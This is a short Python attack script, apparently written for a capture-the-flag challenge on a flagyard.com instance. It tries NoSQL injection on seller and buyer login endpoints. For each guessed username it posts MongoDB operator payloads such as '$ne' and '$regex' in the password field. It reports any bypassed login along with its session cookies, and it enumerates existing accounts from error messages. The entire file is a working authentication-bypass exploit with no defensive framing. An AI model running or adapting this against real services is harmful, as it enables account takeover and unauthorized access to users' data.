import requests

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

usernames = [
    "admin", "administrator", "seller", "owner", "root", "safcsp",
    "flagyard", "nosj", "master", "store", "shop", "vendor", "manager",
    "user", "test", "demo", "buyer", "support", "vip", "system", "first_man_standing"
]

password_payloads = [
    {"$gt": ""},
    {"$ne": None},
    {"$ne": "123456_random_pass"},
    {"$regex": ".*"},
    {"$exists": True}
]

print("=== TESTING NOSQL INJECTION ON CANDIDATE USERNAMES ===")
for ep in ["/login/seller", "/login/buyer"]:
    print(f"\n--- Testing Endpoint: {ep} ---")
    for u in usernames:
        for pw_pay in password_payloads:
            payload = {"username": u, "password": pw_pay}
            r = requests.post(f"{BASE_URL}{ep}", json=payload)
            if "Check your credentials" not in r.text and "not activated" not in r.text and r.status_code != 403:
                print(f"[+] SUCCESS! {ep} Username: '{u}', Password: {pw_pay} -> Status: {r.status_code}, Body: {r.text[:150]}, Cookies: {r.cookies.get_dict()}")
            elif "not activated" in r.text:
                print(f"[!] User '{u}' EXISTS but is not activated.")
                break
